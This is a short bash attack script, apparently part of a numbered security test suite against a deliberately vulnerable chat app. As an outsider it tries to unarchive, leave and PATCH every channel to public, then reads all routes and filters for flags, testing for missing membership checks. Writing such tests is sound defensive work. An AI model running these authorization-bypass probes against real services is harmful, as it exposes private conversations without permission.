#!/usr/bin/env bash
# Attack: change a channel's state through routes that need a role, then read it.
#
# The owner and admins may unarchive a channel and change its settings. A route
# that checks the caller's role but not whether the caller belongs to the channel
# (or checks nothing) lets a stranger reopen an archived channel, or flip a
# private channel to public with PATCH {"is_private": false}, and then read it
# honestly. The outsider first does what any user may do (join the public
# channels), then tries unarchive, leave, and a PATCH that widens the channel on
# every channel id, and reads through every route afterwards.
# This attack changes state on a vulnerable app, so it runs late (number 29).
set -uo pipefail
cd "$(dirname "$0")"; . ./_lib.sh
t=$(outsider)
join_open_workspaces "$t"
for c in $(channel_ids "$t"); do
  api "$t" POST "/api/channels/$c/unarchive"
  api "$t" POST "/api/channels/$c/leave"
  api "$t" PATCH "/api/channels/$c" '{"is_private":false,"is_archived":false}'
  api "$t" PATCH "/api/channels/$c" '{"is_private":false}'
done | flags
forget
sweep_all "$t" | flags
